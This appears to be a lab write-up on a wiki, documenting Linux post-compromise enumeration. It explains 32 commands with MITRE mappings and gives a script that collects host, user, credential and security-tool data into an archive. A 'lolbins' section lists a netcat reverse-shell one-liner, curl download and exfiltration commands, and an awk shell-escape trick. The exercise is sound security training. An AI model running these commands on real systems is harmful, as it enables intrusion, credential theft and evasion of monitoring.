- [[Home]]
# Task 1: Enumeration
## Baseline Commands

### 1. Current user, groups, and privileges
Command: `id` <br>
<img width="538" height="36" alt="{94FC811F-2FE1-416B-949C-7CDA56909B8F}" src="https://github.com/user-attachments/assets/63b81ac4-bebf-429f-89bf-d1c664737a74" />
<br>
What it does: Prints the current account's username, numeric UID/GID, and every supplementary group it belongs to. It's almost always the first command run on a fresh shell because it defines the account's identity and the boundaries of what it can touch. Everything from here is interpreted through the privileges this one line confirms. <br>
Reveals: Group memberships like sudo, docker, or adm immediately flag privilege-escalation paths, and a UID of 0 means the attacker already has full root control. Even the absence of interesting groups tells the attacker how much escalation work is still ahead. <br>
MITRE: T1033, T1087.001 <br>

### 2. Running processes

Command: `ps aux` <br>
<img width="823" height="467" alt="{1698B8F5-2628-4AF4-B39E-0ED7CCBA722A}" src="https://github.com/user-attachments/assets/866c91b2-a01a-44a5-b328-9a51b3f62fe7" />
<br>
What it does: Lists every running process across all users with the owner, PID, CPU/memory use, and full command line (the `a`, `u`, and `x` flags widen it to all users and include processes with no controlling terminal). It's a live snapshot of everything the machine is executing at that moment. <br>
Reveals: Services worth targeting, secrets accidentally passed as command-line arguments (passwords, tokens, connection strings), and whether any security/EDR agents are running. The parent/child PID relationships also hint at how services are launched and could be hijacked. <br>
MITRE: T1057 <br>

### 3. Open network sockets and connections

Command: `ss -tulpn`<br>
<img width="802" height="483" alt="{24DBFB3F-5B3B-4E0D-AE2F-3B02B8A60C56}" src="https://github.com/user-attachments/assets/d1019a44-7529-4f1b-b82e-645ac11151af" />
<br>
What it does: Shows TCP (`t`) and UDP (`u`) listening (`l`) sockets with numeric ports (`n`) and the owning process (`p`). It's the modern replacement for `netstat` and reads socket state directly from the kernel. Pairing a port with its process makes it clear what is actually serving traffic. <br>
Reveals: Which services are exposed and on what ports, plus established connections that hint at trust relationships and lateral-movement targets. Services bound only to localhost also stand out as things reachable once you're already on the box. <br>
MITRE: T1049 <br>

### 4. Running services

Command: `systemctl list-units --type=service --state=running`<br>
<img width="820" height="434" alt="{99C50CF9-C256-479E-9315-7BC17B10AD8F}" src="https://github.com/user-attachments/assets/13b3bc3f-961d-49bb-ac16-fefb4e99bcd1" />
<br>
What it does: Queries systemd for every service unit currently in the running state, giving a clean, de-duplicated inventory of what the host is actively doing. Unlike `ps`, it groups activity by managed service rather than raw process. <br>
Reveals: The box's role (web, database, SMB, etc.) and which long-running services could be hijacked or replaced for persistence. A custom or unusually named service is often where to dig first for weak file permissions. <br>
MITRE: T1007 <br>

### 5. All local user accounts
Command: `cat /etc/passwd` <br>
<img width="724" height="490" alt="{FA7B1CFB-6A53-432D-A6D7-8E10E657ED37}" src="https://github.com/user-attachments/assets/9b6f6f42-d903-4e94-a3bf-3cb762e5cf54" />
<br>
What it does: Dumps the world-readable account database — one line per account with username, UID, GID, home directory, and login shell. Because any user can read it, it's a zero-privilege way to inventory everyone on the system. <br>
Reveals: Valid usernames to target, service accounts, and which users have a real login shell (`/bin/bash`) versus a locked one (`/usr/sbin/nologin`). Low UIDs mark system accounts while UIDs at/above 1000 are the real human users worth attacking. <br>
MITRE: T1087.001 <br>

### 6. All local groups
Command: `cat /etc/group`<br>
<img width="357" height="579" alt="{9AACB4BD-E56B-4D4A-86F8-49F389B9B137}" src="https://github.com/user-attachments/assets/7a582004-84d3-40c8-8162-cbb17a8fbfde" />
What it does: Reads the group database, listing each group's name, GID, and the members assigned to it, which maps out how access is delegated across the host. Reading it alongside /etc/passwd shows the full picture of who belongs to what. <br>
Reveals: High-value group memberships (sudo, docker, adm) that grant elevated access (in this screenshot: syslog, ubuntu, tcarpenter, rnovelli, nkatz). Seeing which humans share a powerful group also points to which accounts to prioritize compromising. <br>
MITRE: T1069.001 <br>

### 7. Users in the sudo (administrators) group
Command: `getent group sudo`<br>
<img width="351" height="37" alt="{E41ED628-49A1-43C0-BB04-635E557C0DA0}" src="https://github.com/user-attachments/assets/ff846948-b1d4-449b-971f-f0fcef680e4f" />
<br>
What it does: Pulls just the sudo group entry through the name service switch, so it resolves local and directory (LDAP/AD) members in one shot rather than grepping the file. This makes it reliable even when accounts live in a central directory instead of /etc/group. <br>
Reveals: Exactly which accounts can escalate to root, so the attacker knows precisely which credentials are worth compromising. It turns a broad list of users into a short, high-value target list. <br>
MITRE: T1069.001 <br>

### 8. Network configuration (IP, gateway, DNS)
Command: `ip addr; ip route; cat /etc/resolv.conf` <br>
<img width="817" height="652" alt="{748875A8-5F91-4BA4-99BE-945D922D6BB9}" src="https://github.com/user-attachments/assets/c7a8fd42-d5f5-47f2-96db-e31aeb1911ab" />
<br>
What it does: `ip addr` lists interfaces and their IPs, `ip route` shows the routing table and default gateway, and `/etc/resolv.conf` holds the configured DNS servers and search domain. Together they describe exactly where the host sits on the network. <br>
Reveals: Internal subnets and gateways to pivot through, plus the DNS infrastructure that can be queried to map the rest of the network. Multiple interfaces or unusual routes can expose a path into a second, more sensitive network segment. <br>
MITRE: T1016 <br>

### 9. Firewall policies
Command: `sudo iptables -L -n -v` <br>
<img width="836" height="57" alt="{E5B791FF-ECCF-4737-BFFB-111B9B9D72E9}" src="https://github.com/user-attachments/assets/acead1eb-808d-4fc2-a53b-e4402e1bad0b" /><br>
What it does: Lists the netfilter rule chains with packet/byte counters (`v`) and numeric addresses/ports (`n`). Reading the kernel firewall tables needs CAP_NET_ADMIN, so it only works as root. The counters also show which rules are actually seeing traffic. <br>
Reveals: Which inbound ports and outbound (egress) paths are permitted, which guides the choice of C2 and exfiltration channels. A permissive egress policy means data can leave freely; a locked-down one forces the attacker toward allowed ports like 443. Requires root so could not execute. <br>
MITRE: T1016 <br>

### 10. ARP table
Command: `ip neigh`<br>
<img width="463" height="36" alt="{0D63854E-857A-4ADF-ACD1-A2D4ED9E76BE}" src="https://github.com/user-attachments/assets/8e3a6f73-c935-4a54-a648-4d7857ec35db" /><br>
What it does: Prints the neighbor/ARP cache — the IP-to-MAC mappings the host has recently talked to on its local segment. These entries build up passively from normal traffic, so no scanning is required to populate it. <br>
Reveals: Other live hosts on the same subnet that are already being communicated with, giving concrete lateral-movement targets without the noise of an active scan. The gateway and any frequently contacted servers stand out as key infrastructure. <br>
MITRE: T1016, T1018 <br>

### 11. SMB sessions
Command: `sudo smbstatus`<br>
<img width="465" height="68" alt="{3D65A954-9B9F-4034-9272-0EB5E40CA76E}" src="https://github.com/user-attachments/assets/70a3c060-20b4-41bf-9e48-0e41f13513d2" />
<br>
What it does: Reports active Samba sessions, share connections, and locked files from the Samba daemon's state. Samba is not installed so it returns nothing. When present it shows which users are connected to which shares in real time. <br>
Reveals: Connected users and shared resources when present; here the empty/error result itself documents that SMB isn't running on this host. Ruling a service out is still useful intelligence because it narrows where the attacker spends effort. <br>
MITRE: T1049<br>

### 12. System information
Command: `uname -a; hostnamectl`<br>
<img width="827" height="195" alt="{BC964C0E-58AC-40B2-9D0B-4DF672A0B43D}" src="https://github.com/user-attachments/assets/bce9b62f-2a43-4f97-88ee-d261ffd63f12" />
<br>
What it does: `uname -a` prints the kernel name, version, and CPU architecture; `hostnamectl` adds the OS release, machine ID, and virtualization type. Together they fingerprint the platform in a couple of lines. <br>
Reveals: The exact OS and kernel version to match against public exploits, plus hostname and platform context for the rest of the engagement. The virtualization/chassis field also tells the attacker whether they're in a VM or container, which shapes escape techniques. <br>
MITRE: T1082  <br>

## Commands to Discover
### 13. Sudo privileges incl NOPASSWD
Command: `sudo -l`<br>
<img width="819" height="115" alt="{FB4B1836-D708-4B36-93F1-8C65166C690E}" src="https://github.com/user-attachments/assets/4b14f138-93d7-45c8-bdfd-ada2c00d86b3" />
<br>
What it does: Lists the sudo rules that apply to the current user — which commands can be run as root and whether a password is required. It reads straight from the sudoers policy, so it reflects exactly what the account is allowed. <br>
Reveals: NOPASSWD entries or sudo rights on exploitable binaries (GTFOBins) are a direct, often instant path to root. Even a single allowed command like an editor, interpreter, or archive tool is frequently enough to spawn a root shell. <br>
MITRE: T1069.001, T1548.003<br>

### 14. Logged-in users, sessions, login history
Command: `who; w; last; lastlog`<br>

What it does: `who`/`w` show who is logged in right now and what they're doing; `last` reads the login history from wtmp; `lastlog` shows each account's most recent login time. Combined, they give both a live view and a historical record of access. <br>
Reveals: Admin activity patterns and source IPs, so an attacker knows when real users are active and when it's safest to operate quietly. The source addresses in `last` also expose trusted jump boxes or admin workstations that make good pivot targets. <br>
MITRE: T1033
 
### 15. Shell command history
Command: `cat ~/.bash_history` <br>
<img width="595" height="604" alt="{185508FB-5B27-49B7-B91F-08D7DB18FF06}" src="https://github.com/user-attachments/assets/056f9175-8733-4b10-a2fc-07ecac36a9dc" />
<br>
What it does: Prints the saved history of commands typed in previous bash sessions for the current user. It's an unfiltered log of what the account's owner actually did at the shell. <br>
Reveals: Credentials, hostnames, and full command lines users have entered — one of the most common places plaintext secrets and passwords leak. It also documents which other systems the user connects to and the tools they rely on, mapping out the next hops. <br>
MITRE: T1552.003 

### 16. Environment variables
Command: `env`<br>
<img width="829" height="450" alt="{F4720C30-2B0B-4F8F-B483-9C8F1532ADE7}" src="https://github.com/user-attachments/assets/8d6657f2-096e-44ff-b03c-2f1c94502d57" />
<br>
What it does: Dumps all environment variables set in the current shell, such as PATH, HOME, and any app-specific settings that got exported. Applications and startup scripts often inject configuration here at runtime. <br>
Reveals: API keys, tokens, and database connection strings are frequently stashed in env vars, making this a quick credential-harvesting win. A modified PATH can also expose a writable directory that's searched before the system ones, which is itself an escalation angle. <br>
MITRE: T1082, T1552

### 17. SUID and SGID binaries
Command: `find / -perm -4000 -type f 2>/dev/null; find / -perm -2000 -type f 2>/dev/null`<br>

What it does: Walks the whole filesystem for files with the SUID (4000) or SGID (2000) bit set, which run with the owner's or group's privileges regardless of who launches them; errors are hidden with `2>/dev/null`. This surfaces programs that quietly cross privilege boundaries. <br>
Reveals: Non-standard or custom SUID binaries are prime local privilege-escalation candidates, especially any listed on GTFOBins. Comparing the results against a stock system quickly highlights anything that shouldn't be there. <br>
MITRE: T1083, T1548.001

### 18. File capabilities
Command: `getcap -r / 2>/dev/null`<br>
<img width="769" height="566" alt="{CDBB33E5-DFE8-465B-AE27-764FE42AAB23}" src="https://github.com/user-attachments/assets/c52bf596-7613-41ce-9ea9-1b700e98bde3" />
<br>
What it does: Recursively lists binaries that have Linux capabilities attached — a finer-grained way to grant specific root powers to a program without making it fully SUID. Capabilities are easy for admins to overlook, so they often go unaudited. <br>
Reveals: Capabilities like cap_setuid or cap_dac_override on the wrong binary allow privilege escalation even when no classic SUID binary is available. Because they're less obvious than SUID bits, they're a favorite for finding overlooked escalation paths. <br>
MITRE: T1083

### 19. Scheduled tasks: cron + systemd timers
Command: `crontab -l; cat /etc/crontab; ls -la /etc/cron.*; systemctl list-timers --all`<br>
<img width="820" height="585" alt="{ADF52143-B27A-497D-AAA3-1D0A3EBB4B1A}" src="https://github.com/user-attachments/assets/01a166cb-ea72-47b1-b824-1cddc9ecb0fc" />
<br>
What it does: Enumerates scheduled work from every source — the user's own crontab, the system crontab, the cron.* drop-in directories, and systemd timer units. Checking all of them avoids missing jobs that live outside the main crontab. <br>
Reveals: A script that runs on a schedule as root, if it's writable or sits in a writable directory, is both an escalation vector and a reliable persistence mechanism. The schedule itself also tells the attacker how long they'd wait for their payload to fire. <br>
MITRE: T1053.003, T1053.006

### 20. Installed security tools / EDR agents
Command: `ps aux | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'; systemctl list-units --type=service | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'`<br>
<img width="825" height="78" alt="{ADCA99B4-8034-48C0-8658-3C0F03DF1CB0}" src="https://github.com/user-attachments/assets/b4c93a2c-c72f-4a6d-8e14-d3eb39398c13" />
<br>
What it does: Greps both the running process list and the systemd service list (case-insensitive) for the names of common EDR and monitoring agents. Checking processes and services together catches tools that are installed but not currently running. <br>
Reveals: What defensive tooling is watching the host, so the attacker can plan to evade, blind, or disable it before acting. An absence of any agent is equally valuable because it means actions are far less likely to be logged or alerted on. <br>
MITRE: T1518.001

### 21. Installed software package inventory
Command: `dpkg -l`<br>
<img width="825" height="581" alt="{6D7818FE-5063-4C9A-B323-D0F62EB23755}" src="https://github.com/user-attachments/assets/a3af9751-bf63-4e86-b587-9550231708f4" />
<br>
What it does: Lists every package installed through the Debian package manager along with its version and a short description. It's a complete software bill of materials for the host in one command. <br>
Reveals: Outdated or known-vulnerable packages to exploit, and installed interpreters/tools the attacker can live off of. Knowing the exact versions lets the attacker line up specific CVEs rather than guessing. <br>
MITRE: T1518

### 22. Kernel version and build
Command: `uname -a; cat /proc/version`<br>
<img width="828" height="94" alt="{567F3DD8-AE9D-4301-9725-318667B97425}" src="https://github.com/user-attachments/assets/248db6d7-2c8d-4cf8-a573-6977d2a2e290" />
<br>
What it does: Reports the running kernel release and, from `/proc/version`, the compiler and build date used to produce it. The build details help pin down exactly which patch level is in use. <br>
Reveals: The precise kernel build needed to pick a matching public privilege-escalation exploit (dirty pipe, dirtycow, etc.). An old build date is a strong signal the box is behind on patches and likely exploitable. <br>
MITRE: T1082

### 23. Mounted filesystems and free disk space
Command: `mount; df -h; cat /etc/fstab`<br>
<img width="834" height="619" alt="{7AA9F2D5-DF2F-4D0B-861E-5466E866FE82}" src="https://github.com/user-attachments/assets/14f41328-1034-4250-89c5-51a8d7383e50" />
<br>
What it does: `mount` shows currently mounted filesystems and their options, `df -h` shows capacity and free space, and `/etc/fstab` lists what mounts at boot. Reading all three shows both the live state and the intended persistent configuration. <br>
Reveals: Network/remote mounts to follow, credentials sometimes stored in fstab options, and which volumes have room to stage stolen data. Mount options like `nosuid` or `noexec` also tell the attacker where their tools and SUID tricks won't work. <br>
MITRE: T1082

### 24. SSH keys, authorized_keys, and config
Command: `ls -la ~/.ssh; cat ~/.ssh/authorized_keys; cat /etc/ssh/sshd_config`<br>
<img width="836" height="595" alt="{DD5D5F94-CAAA-4772-BA1D-184F52F3B1F2}" src="https://github.com/user-attachments/assets/9024f375-515c-4b77-9d83-d341ce17d159" />
<br>
What it does: Lists the user's `.ssh` directory, prints the keys authorized to log in as them, and dumps the SSH server configuration. The config also shows how authentication is enforced server-side. <br>
Reveals: Private keys enable lateral movement to other hosts, and writing to authorized_keys is a clean, password-free persistence method. Settings like PermitRootLogin or PubkeyAuthentication in sshd_config show how hardened (or not) remote access is. <br>
MITRE: T1552.004

### 25. Password hash store — permissions and readability
Command: `ls -l /etc/shadow; cat /etc/shadow`<br>
<img width="448" height="58" alt="{7A8FBE92-0AB4-4535-BDE3-83373BE079FB}" src="https://github.com/user-attachments/assets/9ae543f6-2e86-46b3-a7f5-4af2113483eb" />
<br>
What it does: Checks the permissions on `/etc/shadow` and attempts to read the password hashes it stores. The file is normally root-only (640 owned by root:shadow), so the `cat` fails without elevation. The permission check alone is the point even when the read is denied. <br>
Reveals: If shadow is readable, every account's hash can be pulled for offline cracking; the permission check itself confirms whether that misconfiguration exists. The hash format field also shows the algorithm in use, indicating how fast those hashes would crack. <br>
MITRE: T1003.008

### 26. Authentication events / failed logins
Command: `grep -iE 'fail|invalid' /var/log/auth.log`<br>
<img width="486" height="42" alt="{FDAB5EF8-185E-4FB3-9053-63B905CA661F}" src="https://github.com/user-attachments/assets/878fc926-f14d-4f17-95a4-58888b29082d" />
<br>
What it does: Searches the authentication log for failed and invalid login entries. Reading `/var/log/auth.log` requires root, so as a standard user it's denied here. When accessible it's a running record of every auth attempt against the box. <br>
Reveals: Valid usernames that have been tried, the source IPs of brute-force attempts, and admin login patterns worth blending in with. For an attacker who already has root, the same log is what they'd scrub to cover their tracks. <br>
MITRE: T1087.001

### 27. Running containers / docker socket permissions
Command: `docker ps; ls -l /var/run/docker.sock`<br>
<img width="557" height="136" alt="{4EC6F8E7-21FC-418E-9ACF-677FDCF9E40F}" src="https://github.com/user-attachments/assets/a46f7c9a-4363-4241-96a9-c3e78f042d96" />
<br>
What it does: Lists running containers and checks the permissions on the Docker runtime socket. Docker is not installed and `/var/run/docker.sock` does not exist on this host. The socket's group ownership is what normally decides who can talk to the daemon. <br>
Reveals: A world-writable or group-accessible docker.sock is a trivial route to root/host escape, since anyone who can reach it can mount the host filesystem into a container. Its absence here rules that whole vector out. <br>
MITRE: T1613, T1611

### 28. SELinux or AppArmor status
Command: `sestatus; getenforce; aa-status`<br>
<img width="480" height="152" alt="{711BD972-8FF9-4A3A-9087-615BCB43E12B}" src="https://github.com/user-attachments/assets/383cc14a-7fe5-4070-b828-99c35e9fc60b" />
<br>
What it does: Checks the state of the mandatory access control (MAC) layer. `sestatus` and `getenforce` (SELinux) are not installed here, and `aa-status` (AppArmor) requires root to read its profile state. These layers confine what a process can do even after it's compromised. <br>
Reveals: A permissive or disabled MAC layer removes a major containment barrier, making exploitation and lateral movement far easier. Knowing which system (if any) is enforcing also tells the attacker which bypass techniques they'd need. <br>
MITRE: T1518.001

### 29. Exported NFS / network file shares
Command: `cat /etc/exports; exportfs -v; showmount -e localhost`<br>
<img width="572" height="131" alt="{2AE71DFF-8350-4135-896D-8678E74AFEAF}" src="https://github.com/user-attachments/assets/a108f2b6-bdf7-4d27-8d2e-9dee487fefd8" />
<br>
What it does: Lists configured NFS exports and their options. `/etc/exports` does not exist and both `exportfs` and `showmount` are not installed on this host. When present, these show which directories are shared and to which clients. <br>
Reveals: Exports with no_root_squash let a remote root user write files as root on the server, a classic path to full compromise. Nothing is exported here, so this vector is absent on the target. <br>
MITRE: T1135

### 30. Hostname, FQDN, and domain membership
Command: `hostname -f; hostnamectl; cat /etc/hosts; realm list`<br>
<img width="557" height="388" alt="{3BFD5A23-EF76-4E43-B056-F78ACD22B6B9}" src="https://github.com/user-attachments/assets/947c2683-2c8c-4cf9-838a-174339ac240a" />
<br>
What it does: Resolves the fully qualified domain name, shows machine identity, lists static host mappings, and checks for an Active Directory/LDAP domain join. `realm` is not installed on this host. The /etc/hosts entries capture names the box resolves without touching DNS. <br>
Reveals: Domain membership opens enterprise-wide attack paths, since one set of domain credentials may unlock many machines. `/etc/hosts` entries also hint at internal systems the box talks to that might not appear in DNS at all. <br>
MITRE: T1016, T1082

### 31. World-writable files and directories
Command: `find / -xdev -type d -perm -0002 2>/dev/null; find / -xdev -type f -perm -0002 2>/dev/null`<br>
<img width="824" height="244" alt="{AA147652-ABB9-4B66-9C4B-8968C36B510F}" src="https://github.com/user-attachments/assets/fc82a527-d791-430d-b603-38701614dcd6" />
<br>
What it does: Searches for directories and files writable by any user (`-perm -0002`), staying on one filesystem (`-xdev`) so it doesn't wander into /proc or network mounts. This isolates the spots where an unprivileged user can modify content. <br>
Reveals: World-writable scripts or configs that privileged processes read or execute become straightforward escalation and persistence footholds. A world-writable directory in someone's PATH can also be used to plant a malicious binary that a higher-privileged user runs by accident. <br>
MITRE: T1083

### 32. Files opened by processes 
Command: `lsof -nP; lsof +L1`<br>
<img width="839" height="600" alt="{0CCC7FE0-C703-4DAF-9987-2674E775DD8C}" src="https://github.com/user-attachments/assets/2415d05e-8304-4f2a-a73d-8007e53a8b87" /><br>
<img width="828" height="599" alt="{7CCEE661-6371-4D2D-BF88-B82F1C1D9E49}" src="https://github.com/user-attachments/assets/1d7671ba-f1e8-4007-a10a-112565143698" /><br>
What it does: `lsof -nP` lists open file handles (files, sockets, pipes) without slow name lookups; `+L1` narrows it to files that have been deleted but are still held open. As a standard user it only sees the current account's own processes. <br>
Reveals: Open logs and sockets map out what each process is touching, and deleted-but-open files often hide running malware or secrets that are still live in memory but gone from disk. Some info was revealed but would be much more useful with root, which would expose every process on the system. <br>
MITRE: T1083

## Additional lolbins
### 1. curl 
* **Command**: `curl -s -o /tmp/f http://host/f`
* **Gathers**: Silently (`-s`) downloads remote files to disk (`-o`), and can just as easily POST local files out to an attacker-controlled server.
* **Why an attacker wants it**: It's a trusted, preinstalled binary, so staging more tooling or exfiltrating data blends in with normal web traffic and avoids dropping a custom uploader that AV might flag.
* **MITRE**: T1105, T1048

### 2. nc
* **Command**: `nc -zv target 1-1024` , `nc -e /bin/sh host port`
* **Gathers**: Scans for open ports (`-z` zero-I/O, `-v` verbose) and opens raw TCP/UDP channels between hosts.
* **Why an attacker wants it**: Handles internal port scanning, banner grabbing, and reverse shells / C2 all from one tiny binary, so no extra software has to be smuggled onto the box.
* **MITRE**: T1046, T1095

### 3. awk
* **Command**: `awk 'BEGIN{system("id")}'` , `awk '{print}' /etc/passwd`
* **Gathers**: Reads arbitrary files line by line and can shell out to run commands via `system()`.
* **Why an attacker wants it**: Provides file read and command execution even inside restricted shells, making it a classic GTFOBins bypass when `/bin/bash` is off-limits.
* **MITRE**: T1059.004, T1083

### 4. getent
* **Command**: `getent passwd` , `getent group` , `getent hosts`
* **Gathers**: Pulls user, group, and host records from every configured NSS backend, including LDAP/AD, not just the local files.
* **Why an attacker wants it**: On a domain-joined box it enumerates directory accounts and hosts that `cat /etc/passwd` alone would never show, widening the target list well beyond the local machine.
* **MITRE**: T1087, T1069

### 5. dig
* **Command**: `dig any domain.local` , `dig axfr domain.local @dns` , `host -l domain.local`
* **Gathers**: Queries DNS records and, where a server is misconfigured, attempts a full zone transfer (AXFR) that dumps every record at once.
* **Why an attacker wants it**: DNS maps internal hostnames and services, and a successful zone transfer hands over the entire internal naming scheme, giving a ready-made map of the network to target.
* **MITRE**: T1016, T1018, T1590

# Enumeration Script
Script name: `enumerate.sh`
```
# Runs all 32 commands and writes each to its own file in /tmp/enumeration/.
OUT=/tmp/enumeration
mkdir -p "$OUT"
 
# 1  Current user, groups, privileges
id > "$OUT/01_users_groups_privs" 2>&1
 
# 2  Running processes
ps aux > "$OUT/02_running_processes" 2>&1
 
# 3  Open network sockets and connections
ss -tulpn > "$OUT/03_network_sockets" 2>&1
 
# 4  Running services
systemctl list-units --type=service --state=running > "$OUT/04_running_services" 2>&1
 
# 5  All local user accounts
cat /etc/passwd > "$OUT/05_local_users" 2>&1
 
# 6  All local groups
cat /etc/group > "$OUT/06_local_groups" 2>&1
 
# 7  Users in the sudo group
getent group sudo > "$OUT/07_sudo_group" 2>&1
 
# 8  Network configuration (IP, gateway, DNS)
{ echo "== ip addr =="; ip addr; echo "== ip route =="; ip route; echo "== resolv.conf =="; cat /etc/resolv.conf; } > "$OUT/08_network_config" 2>&1
 
# 9  Firewall policies (root)
iptables -L -n -v > "$OUT/09_firewall" 2>&1
 
# 10 ARP table
ip neigh > "$OUT/10_arp_table" 2>&1
 
# 11 SMB sessions (root; requires samba)
smbstatus > "$OUT/11_smb_sessions" 2>&1
 
# 12 System information
{ echo "== uname -a =="; uname -a; echo "== hostnamectl =="; hostnamectl; } > "$OUT/12_system_info" 2>&1
 
# 13 Sudo privileges incl NOPASSWD
sudo -l > "$OUT/13_sudo_privs" 2>&1
 
# 14 Logged-in users, sessions, login history
{ echo "== who =="; who; echo "== w =="; w; echo "== last =="; last; echo "== lastlog =="; lastlog; } > "$OUT/14_logins_sessions" 2>&1
 
# 15 Shell command history
cat ~/.bash_history > "$OUT/15_shell_history" 2>&1
 
# 16 Environment variables
env > "$OUT/16_env_vars" 2>&1
 
# 17 SUID and SGID binaries
{ echo "== SUID =="; find / -perm -4000 -type f 2>/dev/null; echo "== SGID =="; find / -perm -2000 -type f 2>/dev/null; } > "$OUT/17_suid_sgid" 2>&1
 
# 18 File capabilities
getcap -r / 2>/dev/null > "$OUT/18_file_capabilities"
 
# 19 Scheduled tasks: cron + systemd timers
{ echo "== crontab -l =="; crontab -l 2>&1; echo "== /etc/crontab =="; cat /etc/crontab 2>&1; echo "== /etc/cron.* =="; ls -la /etc/cron.* 2>&1; echo "== timers =="; systemctl list-timers --all; } > "$OUT/19_scheduled_tasks" 2>&1
 
# 20 Installed security tools / EDR agents
{ echo "== processes =="; ps aux | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd' | grep -v grep; echo "== services =="; systemctl list-units --type=service | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'; } > "$OUT/20_security_tools" 2>&1
 
# 21 Installed software package inventory
dpkg -l > "$OUT/21_installed_packages" 2>&1
 
# 22 Kernel version and build
{ echo "== uname -a =="; uname -a; echo "== /proc/version =="; cat /proc/version; } > "$OUT/22_kernel_info" 2>&1
 
# 23 Mounted filesystems and free disk space
{ echo "== mount =="; mount; echo "== df -h =="; df -h; echo "== fstab =="; cat /etc/fstab; } > "$OUT/23_mounts_disk" 2>&1
 
# 24 SSH keys, authorized_keys, config
{ echo "== ~/.ssh =="; ls -la ~/.ssh 2>&1; echo "== authorized_keys =="; cat ~/.ssh/authorized_keys 2>&1; echo "== sshd_config =="; cat /etc/ssh/sshd_config 2>&1; } > "$OUT/24_ssh_keys_config" 2>&1
 
# 25 Password hash store - perms and readability
{ echo "== perms =="; ls -l /etc/shadow; echo "== contents =="; cat /etc/shadow; } > "$OUT/25_shadow_perms" 2>&1
 
# 26 Authentication events / failed logins (root)
grep -iE 'fail|invalid' /var/log/auth.log > "$OUT/26_auth_events" 2>&1
 
# 27 Running containers / docker socket perms
{ echo "== docker ps =="; docker ps 2>&1; echo "== docker.sock =="; ls -l /var/run/docker.sock 2>&1; } > "$OUT/27_containers" 2>&1
 
# 28 SELinux or AppArmor status
{ echo "== sestatus =="; sestatus 2>&1; echo "== getenforce =="; getenforce 2>&1; echo "== aa-status =="; aa-status 2>&1; } > "$OUT/28_mac_status" 2>&1
 
# 29 Exported NFS / network shares
{ echo "== /etc/exports =="; cat /etc/exports 2>&1; echo "== exportfs -v =="; exportfs -v 2>&1; echo "== showmount =="; showmount -e localhost 2>&1; } > "$OUT/29_nfs_exports" 2>&1
 
# 30 Hostname, FQDN, domain membership
{ echo "== hostname -f =="; hostname -f; echo "== hostnamectl =="; hostnamectl; echo "== /etc/hosts =="; cat /etc/hosts; echo "== realm list =="; realm list 2>&1; } > "$OUT/30_hostname_domain" 2>&1
 
# 31 World-writable files and directories
{ echo "== dirs =="; find / -xdev -type d -perm -0002 2>/dev/null; echo "== files =="; find / -xdev -type f -perm -0002 2>/dev/null; } > "$OUT/31_world_writable" 2>&1
 
# 32 Files opened by processes (incl deleted-but-open)
{ echo "== lsof -nP =="; lsof -nP 2>&1; echo "== lsof +L1 =="; lsof +L1 2>&1; } > "$OUT/32_open_files" 2>&1
 
echo "Done. 32 files written to $OUT:"
ls "$OUT"
```
Execution:<br>
<img width="732" height="192" alt="image" src="https://github.com/user-attachments/assets/f4aac899-ff2f-4452-95c0-144acb54d1fd" />

# Compression
Only `tar` and `gzip` were installed on this machine so we'll compress with `tar -z`<br>

Create another directory to hold the archive:
```
mkdir -p /tmp/archive
```

Move needed files to `/tmp/archive`:
```
cp /tmp/enumeration/!(*.sh) /tmp/archive
```

Compress archive:
```
tar -czvf enumeration.tar.gz -C /tmp archive
```

Flag | Meaning
-- | --
-c | Create archive
-z | Compress with gzip
-v | Verbose: list each file as it is added
-f enumeration.tar.gz | Name of the archive file to write
-C /tmp archive | Change to /tmp then add the archive folder

Output:<br>
<img width="650" height="607" alt="image" src="https://github.com/user-attachments/assets/f883bad7-64dc-4ed5-a099-7dd9140ec9d2" />